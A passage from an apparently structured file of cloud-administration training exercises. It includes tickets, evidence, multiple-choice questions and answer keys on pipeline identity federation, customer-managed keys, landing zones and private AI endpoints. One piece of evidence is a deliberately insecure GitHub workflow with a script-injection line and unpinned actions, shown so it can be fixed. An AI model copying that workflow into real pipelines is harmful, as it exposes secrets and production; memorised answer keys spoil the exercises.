      ],
    },
    evidence: [
      {
        id: "audit",
        title: "Audit finding",
        kind: "email",
        body:
          "Subject: Infrastructure pipeline findings\n\nFinding 1: the pipeline signs in to Azure with a client secret stored as a repository secret. It was created 14 months ago and has never been rotated.\nFinding 2: the service principal holds Contributor on the whole production subscription.\nFinding 3: the apply job runs on every push to every branch, with no approval.\nFinding 4: a third-party action is referenced by a branch name, and workflows use the default write permissions.\nFinding 5: the same state file and identity are used for dev, test and prod.\n\nPlease respond with a remediation plan.",
      },
      {
        id: "workflow",
        title: "Current workflow (.github/workflows/infra.yml)",
        kind: "log",
        body:
          "name: infra\non:\n  push:\n    branches: ['**']\n  pull_request_target:\n\njobs:\n  apply:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - uses: acme-tools/terraform-setup@main\n      - run: az login --service-principal -u $CLIENT_ID -p ${{ secrets.AZURE_CLIENT_SECRET }} --tenant $TENANT_ID\n      - run: echo \"Deploying ${{ github.event.pull_request.title }}\"\n      - run: terraform apply -auto-approve",
      },
      {
        id: "federation",
        title: "Federated credential being drafted for production",
        kind: "table",
        body:
          "Setting | Draft value\nIssuer | https://token.actions.githubusercontent.com\nAudience | api://AzureADTokenExchange\nSubject | repo:contoso/infra:environment:prod\nRole | Contributor\nScope | /subscriptions/<SUBSCRIPTION_ID>/resourceGroups/rg-app-prod",
      },
      {
        id: "settings",
        title: "Repository and environment settings today",
        kind: "table",
        body:
          "Setting | Today\nmain branch protection | None\nprod environment | Exists, no required reviewers, any branch may deploy\nPlan identity | Same identity as apply\nState and identity per stage | One shared state and one identity for dev, test and prod",
      },
    ],
    parts: [
      {
        id: "secret",
        kind: "single",
        lesson: 1,
        prompt: "Finding 1 is the long-lived client secret. What is the right fix?",
        options: [
          { id: "a", label: "Use workload identity federation: the workflow gets a short-lived OIDC token, Entra exchanges it for an Azure token and no secret is stored." },
          { id: "b", label: "Keep the client secret but rotate it every year." },
          { id: "c", label: "Move the secret to a file in the repository so everyone can find it." },
          { id: "d", label: "Give the pipeline an Owner role so it never needs to re-authenticate." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: federation removes the stored secret entirely. A rotated secret is still a secret that can leak, and a more powerful role does not fix the sign-in method.",
      },
      {
        id: "credential",
        kind: "table",
        lesson: 1,
        prompt: "Review the draft federated credential. For each setting, say whether it is right as drafted.",
        columns: ["Verdict"],
        rows: [
          { id: "subject", label: "Subject: repo:contoso/infra:environment:prod", cells: [{ id: "subject", column: "Verdict" }] },
          { id: "scope", label: "Scope: the rg-app-prod resource group", cells: [{ id: "scope", column: "Verdict" }] },
          { id: "audience", label: "Audience: api://AzureADTokenExchange", cells: [{ id: "audience", column: "Verdict" }] },
          { id: "secret", label: "Also keeping the old client secret \"just in case\"", cells: [{ id: "secret", column: "Verdict" }] },
        ],
        options: [
          { id: "ok", label: "Correct: keep it" },
          { id: "remove", label: "Wrong: remove it" },
          { id: "narrow", label: "Wrong: widen it to every branch" },
          { id: "defer", label: "Wrong: decide later" },
        ],
        answer: { secret: "remove", subject: "ok", scope: "ok", audience: "ok" },
        explanation:
          "Lesson 1: tying the subject to the prod environment means only jobs that passed the approval gate can sign in, the resource-group scope is narrower than the subscription, and the audience is the standard value. A leftover secret defeats the point of federation.",
      },
      {
        id: "protection",
        kind: "multi",
        lesson: 2,
        prompt: "Finding 3 says any contributor can trigger a production apply. Which settings fix this? Choose all that apply.",
        options: [
          { id: "pr", label: "Protect main: changes only by pull request with at least one approval from someone other than the author" },
          { id: "reviewers", label: "Add required reviewers to the prod environment and limit it to the main branch" },
          { id: "admins", label: "Include administrators in the rules so there is no quiet bypass" },
          { id: "codeowners", label: "Use CODEOWNERS so changes to workflow files need the platform team" },
          { id: "label", label: "Keep the prod environment with no reviewers, since it already works as a label" },
          { id: "self", label: "Let the author approve their own deployment to save time" },
        ],
        answer: ["pr", "reviewers", "admins", "codeowners"],
        explanation:
          "Lesson 2: branch protection, an environment with required reviewers and a branch limit, and CODEOWNERS on workflow files put people between a change and production. An environment without reviewers is only a label, and self-approval breaks separation of duties.",
      },
      {
        id: "split",
        kind: "table",
        lesson: 3,
        prompt: "Design the plan and apply split. For each job, pick the identity and trigger it should use.",
        columns: ["Setting"],
        rows: [
          { id: "plan", label: "Plan job on pull requests", cells: [{ id: "plan", column: "Setting" }] },
          { id: "apply", label: "Apply job on merge to main", cells: [{ id: "apply", column: "Setting" }] },
        ],
        options: [
          { id: "readonly", label: "Read-only identity with the pull_request subject; shows the plan to reviewers" },
          { id: "writer", label: "Write identity with the environment:prod subject; runs after approval" },
          { id: "any", label: "One powerful identity on every push to any branch" },
        ],
        answer: { plan: "readonly", apply: "writer" },
        explanation:
          "Lesson 3: use different identities, so a pull request from a branch cannot change anything. Planning is read-only and shows reviewers the change, and only the apply identity, tied to the approved prod environment, can write.",
      },
      {
        id: "workflowfix",
        kind: "multi",
        lesson: 4,
        prompt: "Look at the current workflow. Which changes reduce its supply-chain and injection risk? Choose all that apply.",
        options: [
          { id: "sha", label: "Pin acme-tools/terraform-setup to a full commit SHA instead of @main" },
          { id: "env", label: "Pass the pull request title through an environment variable instead of putting it in the run command" },
          { id: "perm", label: "Set the workflow permissions to contents: read and grant more only per job" },
          { id: "target", label: "Stop using pull_request_target to run untrusted code with secrets" },
          { id: "lock", label: "Commit .terraform.lock.hcl and pin module versions" },
          { id: "write", label: "Grant write-all token permissions so jobs never fail on permissions" },
        ],
        answer: ["sha", "env", "perm", "target", "lock"],
        explanation:
          "Lesson 4: a branch name can be moved, so pin to a commit SHA. A pull request title put in a run command is script injection, so pass it as environment data. Read-only default permissions, avoiding pull_request_target and a committed lock file all shrink what an attacker can reach. write-all does the opposite.",
      },
      {
        id: "promotion",
        kind: "order",
        lesson: 5,
        prompt: "Put the path of one change to production in order.",
        items: [
          { id: "prod", label: "Prod stage: environment approval, then plan review and apply with the prod identity" },
          { id: "dev", label: "Dev stage: deploy automatically with the dev parameter file and dev identity" },
          { id: "test", label: "Test stage: run automatic checks and integration tests with the test identity" },
          { id: "build", label: "Merge the reviewed pull request to main so the same code is used in every stage" },
        ],
        answer: ["build", "dev", "test", "prod"],
        explanation:
          "Lesson 5: build once and promote the same change, dev then test, and only prod sits behind the approval gate. Each stage has its own identity and state, and only the parameters differ.",
      },
      {
        id: "reply",
        kind: "single",
        lesson: 2,
        prompt: "Dr Okafor asks for a one-line summary of the remediation. Which is correct?",
        options: [
          { id: "a", label: "Replace the secret with a federated credential scoped to the prod environment, require reviewers and branch protection, split a read-only plan from a gated apply, pin and lock the pipeline's dependencies, and give each stage its own identity and state." },
          { id: "b", label: "Rotate the secret quarterly and add a warning banner to the repository." },
          { id: "c", label: "Remove the apply job so nothing is deployed from the pipeline any more." },
          { id: "d", label: "Make the production identity an Owner so approvals are unnecessary." },
        ],
        answer: "a",
        explanation:
          "Lessons 1 to 5: the answer addresses each audit finding with the controls the module teaches, instead of a cosmetic change or removing the pipeline.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "data-protection-and-encryption-in-the-cloud",
    slug: "protect-customer-data-at-rest",
    ticket: {
      id: "REQ-3053",
      title: "Protect Customer Data at Rest",
      priority: "High",
      from: "Priya Nair, Compliance Lead",
      request:
        "A customer's contract says we must control our own encryption keys. Can we? Please classify what we hold, work out which controls it needs, set up customer-managed keys with yearly rotation, and write down what happens if a key is lost.",
      requirements: [
        "Use the evidence on this page: Priya's note, the data inventory, the storage account settings and the draft key plan.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Priya's note",
        kind: "email",
        body:
          "Subject: Customer contract: our own keys\n\nHi,\nOur new retail customer's contract says customer records must be encrypted with keys we control, rotated at least yearly, and that we can show how we would recover if a key is lost. Staff rota and the public brochures are not covered. Everything is in Azure, with some log exports copied to an S3 bucket for a partner.\nThanks, Priya",
      },
      {
        id: "inventory",
        title: "Data inventory",
        kind: "table",
        body:
          "Data | Where | Today\nMarketing brochures | Public blob container | Public, platform-managed key\nStaff rota | SharePoint | Sign-in required\nCustomer records | stcustomerprod storage account and sql-customers database | Platform-managed key, public network access enabled\nCustomer record exports | S3 bucket partner-exports | Default S3 encryption\nTLS certificate for orders.example.com | Installed by hand on a VM | Expires in 11 days",
      },
      {
        id: "account",
        title: "Storage account settings",
        kind: "log",
        body:
          "$ az storage account show --name stcustomerprod --resource-group rg-customer \\\n    --query \"{keySource:encryption.keySource, httpsOnly:enableHttpsTrafficOnly, minTls:minimumTlsVersion, publicBlob:allowBlobPublicAccess}\"\n\n{\n  \"keySource\": \"Microsoft.Storage\",\n  \"httpsOnly\": true,\n  \"minTls\": \"TLS1_0\",\n  \"publicBlob\": true\n}",
      },
      {
        id: "plan",
        title: "Draft key plan",
        kind: "note",
        body:
          "Key vault: kv-customer-prod, one region, one subscription, soft delete on, purge protection off.\nKey: stg-cmk, rotation policy: rotate 365 days after creation, notify 30 days before expiry.\nStorage account: no identity assigned yet.\nRecovery plan: none written. Key backup: none taken.\nAlerts: sent to a shared mailbox nobody checks.",
      },
    ],
    parts: [
      {
        id: "classify",
        kind: "table",
        lesson: 1,
        prompt: "Classify each item in the inventory.",
        columns: ["Level"],
        rows: [
          { id: "brochures", label: "Marketing brochures", cells: [{ id: "brochures", column: "Level" }] },
          { id: "rota", label: "Staff rota", cells: [{ id: "rota", column: "Level" }] },
          { id: "records", label: "Customer records", cells: [{ id: "records", column: "Level" }] },
          { id: "exports", label: "Customer record exports in S3", cells: [{ id: "exports", column: "Level" }] },
        ],
        options: [
          { id: "public", label: "Public" },
          { id: "general", label: "General (internal)" },
          { id: "confidential", label: "Confidential" },
          { id: "high", label: "Highly Confidential" },
        ],
        answer: { brochures: "public", rota: "general", records: "high", exports: "high" },
        explanation:
          "Lesson 1: classify by the harm exposure would cause. Copies of customer records in exports and backups carry the same level as the original, which is a common thing to forget.",
      },
      {
        id: "transit",
        kind: "multi",
        lesson: 2,
        prompt: "Which changes to the storage account settings improve its protection of customer data? Choose all that apply.",
        options: [
          { id: "tls", label: "Require TLS 1.2 or later instead of TLS 1.0" },
          { id: "blob", label: "Block anonymous blob public access" },
          { id: "https", label: "Keep HTTPS-only traffic required" },
          { id: "default", label: "Rely on default encryption, since it makes the other settings unnecessary" },
          { id: "tls10", label: "Allow TLS 1.0 for compatibility with one old client" },
        ],
        answer: ["tls", "blob", "https"],
        explanation:
          "Lesson 2: encryption at rest is on by default, but it protects the media, not the application, so a public container still hands out plaintext. Require TLS 1.2 or later and refuse anonymous access.",
      },
      {
        id: "rest",
        kind: "single",
        lesson: 4,
        prompt: "Priya asks why we cannot just rely on the default encryption. What is the correct answer?",
        options: [
          { id: "a", label: "The default uses keys the provider manages. The contract needs keys the company controls, so we need a customer-managed key in a vault we control." },
          { id: "b", label: "Default encryption is off and must be switched on first." },
          { id: "c", label: "Customer-managed keys encrypt data twice, which is always required." },
          { id: "d", label: "The contract is satisfied by turning on TLS." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: platform-managed keys are the default. A customer-managed key lets you decide when it is used, rotated, disabled or deleted, which is what the contract asks for.",
      },
      {
        id: "cmkorder",
        kind: "order",
        lesson: 4,
        prompt: "Put the steps to switch the storage account to a customer-managed key in order.",
        items: [
          { id: "switch", label: "Switch the account's key source to the Key Vault key" },
          { id: "role", label: "Grant the account's identity the Key Vault Crypto Service Encryption User role on the vault" },
          { id: "vault", label: "Create the vault with soft delete and purge protection, then create the key" },
          { id: "identity", label: "Assign a managed identity to the storage account" },
        ],
        answer: ["vault", "identity", "role", "switch"],
        explanation:
          "Lesson 4: the vault and key must exist with protection on first, the service then needs an identity, that identity needs permission on the key, and only then can the account switch to it. Doing the switch before the role would leave the account unable to read its own data.",
      },
      {
        id: "keyplan",
        kind: "table",
        lesson: 4,
        prompt: "Review the draft key plan. For each line, say whether it is right as drafted or needs a change.",
        columns: ["Verdict"],
        rows: [
          { id: "purge", label: "Purge protection off", cells: [{ id: "purge", column: "Verdict" }] },
          { id: "rotation", label: "Rotate 365 days after creation, notify 30 days before expiry", cells: [{ id: "rotation", column: "Verdict" }] },
          { id: "region", label: "Vault, data and the only admin in one region and one subscription, with no backup", cells: [{ id: "region", column: "Verdict" }] },
        ],
        options: [
          { id: "ok", label: "Right as drafted" },
          { id: "fix", label: "Needs a change" },
          { id: "drop", label: "Should be dropped" },
        ],
        answer: { purge: "fix", rotation: "ok", region: "fix" },
        explanation:
          "Lesson 4: a vault used for customer-managed keys must have purge protection on, or deleting the key makes the data unreadable for good. Yearly rotation with a notice meets the contract. A single region, a single admin and no key backup leave no recovery path.",
      },
      {
        id: "certdlp",
        kind: "multi",
        lesson: 3,
        prompt: "The inventory shows a certificate that expires in 11 days and alerts that go to a shared mailbox nobody checks. Which actions fit the lessons? Choose all that apply.",
        options: [
          { id: "auto", label: "Use a certificate that renews automatically, with DNS validation left in place" },
          { id: "alert", label: "Put an alert on certificate expiry and send it to a named owner" },
          { id: "list", label: "Keep a list of every certificate and its owner" },
          { id: "hand", label: "Install renewed certificates by hand and set a calendar reminder" },
          { id: "disable", label: "Disable certificate checks in the application so the error goes away" },
        ],
        answer: ["auto", "alert", "list"],
        explanation:
          "Lesson 3: lifetimes are getting shorter, so renewal must be automated, and expiry needs an alert with an owner. Disabling certificate checks hides the problem.",
      },
      {
        id: "recovery",
        kind: "order",
        lesson: 5,
        prompt: "Priya asks for the recovery steps if the key is lost or deleted. Put the plan in order.",
        items: [
          { id: "test", label: "Test the plan once and record how long it took" },
          { id: "owners", label: "Write who is called and who may restore the key" },
          { id: "backup", label: "Back up the key and store the backup somewhere separate from the vault" },
          { id: "restore", label: "Write the steps to restore the key or recover the vault, such as from soft delete" },
        ],
        answer: ["owners", "backup", "restore", "test"],
        explanation:
          "Lesson 5: a recovery plan names who is called, where the key backup is kept, how the vault is restored and how long it takes, and it is tested once so you know it works.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "enterprise-landing-zones-and-management-group-design",
    slug: "stand-up-a-landing-zone-for-a-new-team",
    ticket: {
      id: "REQ-3058",
      title: "Stand Up a Landing Zone for a New Team",
      priority: "High",
      from: "Marcus Webb, Head of Retail Platforms",
      request:
        "The Orders team starts on Monday and needs a governed subscription with networking, policy and budgets in place. Please place it correctly, set the guardrails and the baseline, and make sure it cannot cause trouble for the other teams.",
      requirements: [
        "Use the evidence on this page: Marcus's note, the management group tree, the vending request and the policy list.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Marcus's note",
        kind: "email",
        body:
          "Subject: Orders team subscription by Monday\n\nHi,\nThe Orders team is building a customer-facing order system that stays on our private network, with internal staff apps behind the company VPN and no direct internet exposure. We also have a separate team, Labs, who want to try new services with no link to company networks. Budget for Orders is 2,000 a month. We only operate in West Europe and North Europe.\nThanks, Marcus",
      },
      {
        id: "tree",
        title: "Management group tree today",
        kind: "table",
        body:
          "Group | Parent | Holds\nTenant root group | none | Contoso (top group)\nContoso | Tenant root | Platform, Landing zones, Sandbox, Decommissioned\nPlatform | Contoso | Identity, Management, Connectivity subscriptions\nLanding zones | Contoso | Corp, Online\nCorp | Landing zones | Private workloads connected to the hub network\nOnline | Landing zones | Internet-facing workloads\nSandbox | Contoso | Experiments, no connection to company networks\nDecommissioned | Contoso | Retired subscriptions awaiting deletion",
      },
      {
        id: "request",
        title: "Draft vending request (orders.yaml)",
        kind: "log",
        body:
          "name: app-orders-prod\nmanagementGroup: ???\nenvironment: prod\nowner: orders-team@contoso.example\ncostCenter: CC-1042\nnetwork:\n  addressSpace: 10.0.0.0/16\nbudgetMonthly: 2000\n\nAddress ranges already allocated: hub 10.0.0.0/22, app-shop-prod 10.20.0.0/24, app-hr-prod 10.20.1.0/24",
      },
      {
        id: "policies",
        title: "Guardrails being considered",
        kind: "table",
        body:
          "Policy | Proposed effect | Proposed scope\nAllowed locations (westeurope, northeurope) | Deny | Contoso\nDeny public IP addresses | Deny | Corp\nRequire diagnostic settings to the central workspace | DeployIfNotExists | Landing zones\nRequire cost-center tag | Audit first, then Deny | Landing zones",
      },
    ],
    parts: [
      {
        id: "designareas",
        kind: "table",
        lesson: 1,
        prompt: "Marcus's note raises several questions. Match each to the design area that owns the answer.",
        columns: ["Design area"],
        rows: [
          { id: "billing", label: "Which budget the subscription is charged to", cells: [{ id: "billing", column: "Design area" }] },
          { id: "network", label: "Which address range the Orders network gets, without overlap", cells: [{ id: "network", column: "Design area" }] },
          { id: "governance", label: "Which regions may be used and which resources are blocked", cells: [{ id: "governance", column: "Design area" }] },
          { id: "automation", label: "Creating the subscription from a request in Git, not by hand", cells: [{ id: "automation", column: "Design area" }] },
        ],
        options: [
          { id: "billing", label: "Billing and Microsoft Entra tenant" },
          { id: "network", label: "Network topology and connectivity" },
          { id: "governance", label: "Governance" },
          { id: "automation", label: "Platform automation and DevOps" },
          { id: "identity", label: "Identity and access management" },
        ],
        answer: { billing: "billing", network: "network", governance: "governance", automation: "automation" },
        explanation:
          "Lesson 1: the eight design areas each own a set of questions. Billing structure, network ranges, governance rules and automation are separate areas the platform team must answer for every new landing zone.",
      },
      {
        id: "placement",
        kind: "table",
        lesson: 2,
        prompt: "Place each subscription in the right management group using the tree.",
        columns: ["Management group"],
        rows: [
          { id: "orders", label: "app-orders-prod: private, connected to the hub, staff apps only", cells: [{ id: "orders", column: "Management group" }] },
          { id: "labs", label: "Labs team subscription: experiments, no link to company networks", cells: [{ id: "labs", column: "Management group" }] },
          { id: "hub", label: "Shared connectivity subscription holding the hub network", cells: [{ id: "hub", column: "Management group" }] },
        ],
        options: [
          { id: "corp", label: "Corp" },
          { id: "online", label: "Online" },
          { id: "sandbox", label: "Sandbox" },
          { id: "platform", label: "Platform" },
          { id: "decom", label: "Decommissioned" },
        ],
        answer: { orders: "corp", labs: "sandbox", hub: "platform" },
        explanation:
          "Lesson 2: group subscriptions by the rules they share. Private workloads that connect to the hub go in Corp, experiments with no company network go in Sandbox, and shared services such as connectivity sit under Platform.",
      },
      {
        id: "hierarchy",
        kind: "multi",
        lesson: 2,
        prompt: "Which design rules should the platform team follow for the hierarchy? Choose all that apply.",
        options: [
          { id: "policy", label: "Group subscriptions by the policy and compliance they share, not by the org chart" },
          { id: "shallow", label: "Keep the hierarchy shallow, usually three or four levels" },
          { id: "default", label: "Set a default management group so new subscriptions do not land unmanaged under the root" },
          { id: "check", label: "Check what policies and roles a subscription will inherit before moving it" },
          { id: "org", label: "Mirror the reporting lines, and reorganize whenever a team moves" },
          { id: "root", label: "Put new subscriptions directly under the tenant root group" },
        ],
        answer: ["policy", "shallow", "default", "check"],
        explanation:
          "Lesson 2: policy needs change rarely while teams move often, so design by policy needs. A shallow tree is easier to reason about, a default group keeps new subscriptions managed and checking inheritance first avoids surprises.",
      },
      {
        id: "request",
        kind: "table",
        lesson: 3,
        prompt: "Complete the vending request for Orders. For each field, pick the right value.",
        columns: ["Value"],
        rows: [
          { id: "group", label: "managementGroup", cells: [{ id: "group", column: "Value" }] },
          { id: "address", label: "network.addressSpace", cells: [{ id: "address", column: "Value" }] },
        ],
        options: [
          { id: "corp", label: "corp" },
          { id: "online", label: "online" },
          { id: "free", label: "10.20.2.0/24: free, inside the company range, no overlap" },
          { id: "overlap", label: "10.20.0.0/24: already allocated to app-shop-prod" },
          { id: "wide", label: "10.0.0.0/16: overlaps the hub" },
        ],
        answer: { group: "corp", address: "free" },
        explanation:
          "Lesson 3: the request must name the group the subscription inherits policy from and a range that does not overlap anything already allocated. The draft 10.0.0.0/16 would overlap the hub and the other subscriptions.",
      },
      {
        id: "baseline",
        kind: "multi",
        lesson: 3,
        prompt: "What should the vending baseline put in place before the team gets access? Choose all that apply.",
        options: [
          { id: "tags", label: "Tags for owner, cost center and environment" },
          { id: "budget", label: "A 2,000 monthly budget with alerts" },
          { id: "rbac", label: "RBAC for the Orders team at the smallest scope that works" },
          { id: "diag", label: "Diagnostic settings that send logs to the central workspace" },
          { id: "peer", label: "A virtual network peered to the hub with the non-overlapping range" },
          { id: "owner", label: "Owner at the tenant root for every member of the Orders team" },
        ],
        answer: ["tags", "budget", "rbac", "diag", "peer"],
        explanation:
          "Lesson 3: a baseline makes every new subscription the same from the first minute: tags, a budget, scoped access, central logs and, for Corp, a peered network. Granting Owner at the root would defeat the guardrails.",
      },
      {
        id: "guardrails",
        kind: "table",
        lesson: 4,
        prompt: "Review the proposed guardrails. For each, say whether it is right as drafted or needs a change.",
        columns: ["Verdict"],
        rows: [
          { id: "locations", label: "Allowed locations, Deny, at Contoso", cells: [{ id: "locations", column: "Verdict" }] },
          { id: "publicip", label: "Deny public IP addresses, at Corp", cells: [{ id: "publicip", column: "Verdict" }] },
          { id: "diag", label: "Diagnostic settings, DeployIfNotExists, at Landing zones (with no managed identity or remediation task planned)", cells: [{ id: "diag", column: "Verdict" }] },
          { id: "tag", label: "Cost-center tag: audit first, then switch to Deny", cells: [{ id: "tag", column: "Verdict" }] },
        ],
        options: [
          { id: "ok", label: "Right as drafted" },
          { id: "identity", label: "Needs a managed identity with a role, plus a remediation task for existing resources" },
          { id: "root", label: "Should move to the tenant root group" },
          { id: "drop", label: "Should be dropped" },
        ],
        answer: { diag: "identity", locations: "ok", publicip: "ok", tag: "ok" },
        explanation:
          "Lesson 4: Deny at the right group works as planned, and auditing first before Deny is the safe rollout. DeployIfNotExists needs a managed identity with the right role to make changes, and existing resources need a remediation task.",
      },
      {
        id: "aws",
        kind: "table",
        lesson: 5,
        prompt: "Marcus asks how the same design looks in AWS. Match each Azure idea to its AWS equivalent.",
        columns: ["AWS equivalent"],
        rows: [
          { id: "mg", label: "Management group", cells: [{ id: "mg", column: "AWS equivalent" }] },
          { id: "sub", label: "Subscription", cells: [{ id: "sub", column: "AWS equivalent" }] },
          { id: "deny", label: "Azure Policy with the Deny effect", cells: [{ id: "deny", column: "AWS equivalent" }] },
          { id: "vend", label: "Subscription vending", cells: [{ id: "vend", column: "AWS equivalent" }] },
        ],
        options: [
          { id: "ou", label: "Organizational unit (OU)" },
          { id: "account", label: "Account" },
          { id: "scp", label: "Service control policy (SCP)" },
          { id: "factory", label: "Account Factory or Account Factory for Terraform" },
          { id: "config", label: "AWS Config rule" },
        ],
        answer: { mg: "ou", sub: "account", deny: "scp", vend: "factory" },
        explanation:
          "Lesson 5: Organizations uses OUs and accounts where Azure uses management groups and subscriptions. SCPs are the preventive guardrail and Account Factory is the vending equivalent. Remember an SCP only limits permissions, it never grants any.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "governing-ai-workloads-in-the-cloud",
    slug: "lock-down-the-teams-ai-endpoint",
    ticket: {
      id: "REQ-3064",
      title: "Lock Down the Team's AI Endpoint",
      priority: "High",
      from: "Mei Tanaka, Head of Support Engineering",
      request:
        "My team put a chat model behind a new Azure OpenAI resource last month. Security says it has a public address and one shared key that four apps and two contractors use, and Finance cannot see what it costs us. Please make it private, get rid of the shared key safely, stop one app starving the others, and make sure the cost lands on my team.",
      requirements: [
        "Use the evidence on this page: Mei's note, the resource settings, the usage log and the proposed change plan.",
        "Complete all six parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Mei's note",
        kind: "email",
        body:
          "Subject: AI endpoint: please lock it down\n\nHi,\nThe resource is aoai-support-prod in rg-ai, UK South. One deployment, chat-prod, shared by the ticket-summary app, the chat widget, the nightly report job and the QA tool. Everyone uses the same key from a config file. Last Friday the report job looped on errors and the chat widget stopped working for two hours. Security wants it private, and the data must stay in the UK. Finance wants the cost charged to Support.\nMei",
      },
      {
        id: "settings",
        title: "Resource settings",
        kind: "log",
        body:
          "$ az cognitiveservices account show --name aoai-support-prod --resource-group rg-ai \\\n    --query \"{publicAccess:properties.publicNetworkAccess, localAuth:properties.disableLocalAuth, tags:tags}\"\n\n{\n  \"publicAccess\": \"Enabled\",\n  \"localAuth\": false,\n  \"tags\": null\n}\n\n$ az cognitiveservices account deployment show --name aoai-support-prod --resource-group rg-ai --deployment-name chat-prod --query sku\n{ \"name\": \"GlobalStandard\", \"capacity\": 200 }\n\n$ nslookup aoai-support-prod.openai.azure.com   (from a VM in vnet-support)\nAddress: 20.50.0.7",
      },
      {
        id: "usage",
        title: "Usage and errors, last Friday",
        kind: "table",
        body:
          "App | Calls | Result\nTicket-summary app | 1,900 | Mostly 200\nChat widget | 2,300 | 41% returned 429\nNightly report job | 61,000 | Retried every 100 ms after a 429, no delay\nQA tool | 150 | Mostly 200",
      },
      {
        id: "plan",
        title: "Proposed change plan",
        kind: "note",
        body:
          "1. Disable public network access.\n2. Disable local authentication (keys).\n3. Add a private endpoint in vnet-support.\n4. Give each app a managed identity and the Cognitive Services OpenAI User role on the resource.\n5. Create the private DNS zone and link it to the virtual network.\nNote: the contractors' laptops are outside the virtual network.",
      },
    ],
    parts: [
      {
        id: "hosting",
        kind: "single",
        lesson: 1,
        prompt: "Security says the data must stay in the UK. The deployment type is GlobalStandard. What should you tell Mei?",
        options: [
          { id: "a", label: "A global type may process in any region. Check the data location policy and move to a regional or data zone type that keeps processing in the chosen geography if the policy requires it." },
          { id: "b", label: "The resource is in UK South, so processing is always in the UK whatever the deployment type." },
          { id: "c", label: "Switch to provisioned throughput, which always keeps data in the UK." },
          { id: "d", label: "Nothing to check: the deployment type only affects the price." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: the deployment type sets where processing happens and how you pay. A resource's region is not the same as where a global deployment processes prompts, so match the type to the policy and check the provider's data location documentation.",
      },
      {
        id: "network",
        kind: "order",
        lesson: 2,
        prompt: "Put the steps to make the endpoint private and remove the shared key in a safe order.",
        items: [
          { id: "keys", label: "Disable local authentication so keys stop working" },
          { id: "public", label: "Disable public network access" },
          { id: "identity", label: "Give each app a managed identity with the OpenAI User role and switch it to that identity" },
          { id: "pe", label: "Create the private endpoint and the private DNS zone, linked to the virtual network, and check the name resolves to a 10.x address" },
        ],
        answer: ["pe", "public", "identity", "keys"],
        explanation:
          "Lesson 2: build the private path and its DNS first, close the public path once the name resolves privately, move every app to an identity, and disable keys last. Disabling keys before every app uses an identity causes an outage.",
      },
      {
        id: "plancheck",
        kind: "table",
        lesson: 2,
        prompt: "Review each line of the proposed change plan.",
        columns: ["Verdict"],
        rows: [
          { id: "order", label: "Disable public access and keys first (steps 1 and 2), then build the rest", cells: [{ id: "order", column: "Verdict" }] },
          { id: "dns", label: "Create the private DNS zone and link it (step 5)", cells: [{ id: "dns", column: "Verdict" }] },
          { id: "role", label: "Grant each app Cognitive Services OpenAI User at the resource scope (step 4)", cells: [{ id: "role", column: "Verdict" }] },
        ],
        options: [
          { id: "ok", label: "Right as drafted" },
          { id: "fix", label: "Needs a change" },
          { id: "drop", label: "Should be dropped" },
        ],
        answer: { order: "fix", dns: "ok", role: "ok" },
        explanation:
          "Lesson 2: disabling public access and keys before the private endpoint, DNS and identities exist would cut every caller off. The DNS zone is needed or the name still resolves to a public address, and the OpenAI User role is the narrow role a calling app needs.",
      },
      {
        id: "contractors",
        kind: "single",
        lesson: 2,
        prompt: "The two contractors work from laptops outside the virtual network. What is the right way to deal with them?",
        options: [
          { id: "a", label: "Give them a way into the connected network, and an identity with the OpenAI User role, rather than re-enabling public access or sharing the key." },
          { id: "b", label: "Leave public network access enabled for everyone so the contractors keep working." },
          { id: "c", label: "Keep the shared key enabled just for the contractors." },
          { id: "d", label: "Give the contractors the Contributor role on the resource." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: callers reach a private endpoint only from the network or a connected one, and each caller should have its own identity. Re-enabling public access or keeping the key keeps the leak risk alive, and Contributor lets someone manage the resource, which they do not need.",
      },
      {
        id: "throttle",
        kind: "multi",
        lesson: 3,
        prompt: "Look at the usage table. Which actions fix the way one app starved the others? Choose all that apply.",
        options: [
          { id: "backoff", label: "Make the report job retry with exponential backoff and respect the Retry-After header" },
          { id: "split", label: "Give the report job its own deployment, or put a gateway in front that limits tokens per caller" },
          { id: "quota", label: "Divide the subscription quota between deployments on purpose, and request an increase if needed" },
          { id: "instant", label: "Have the report job retry immediately in a loop until it succeeds" },
          { id: "capacity", label: "Raise the deployment capacity and assume the quota increase is automatic" },
        ],
        answer: ["backoff", "split", "quota"],
        explanation:
          "Lesson 3: after a 429 a client should back off and respect Retry-After. One deployment shared by every app has no per-caller limit, so separate deployments or a gateway keep one app from exhausting it. Quota is divided between deployments and an increase can need approval.",
      },
      {
        id: "cost",
        kind: "table",
        lesson: 3,
        prompt: "Decide what each cost control is for.",
        columns: ["Purpose"],
        rows: [
          { id: "tag", label: "Tag the resource owner=support-team and costcenter=cc-4410", cells: [{ id: "tag", column: "Purpose" }] },
          { id: "budget", label: "Add a budget and an alert on rg-ai", cells: [{ id: "budget", column: "Purpose" }] },
          { id: "estimate", label: "Estimate monthly spend from input and output tokens at their separate prices", cells: [{ id: "estimate", column: "Purpose" }] },
        ],
        options: [
          { id: "chargeback", label: "Charge the cost back to the team that caused it" },
          { id: "warn", label: "Warn early when spending grows faster than planned" },
          { id: "forecast", label: "Forecast the bill before the change" },
          { id: "secure", label: "Block unauthorised callers" },
        ],
        answer: { tag: "chargeback", budget: "warn", estimate: "forecast" },
        explanation:
          "Lesson 3: tags let cost analysis group the bill by team for chargeback. A budget and alert catch token spend, which can move faster than other services, and an estimate uses tokens, not the number of requests, with input and output priced separately.",
      },
    ],
  },
  {
    "path": "cloud-administration",
    "module": "cost-optimization-and-rightsizing",
    "slug": "cut-the-compute-bill-by-a-fifth",
    "ticket": {
      "id": "REQ-3056",
      "title": "Cut the Compute Bill",
      "priority": "Normal",
      "from": "Sofia Patel, Cloud Finance Lead",
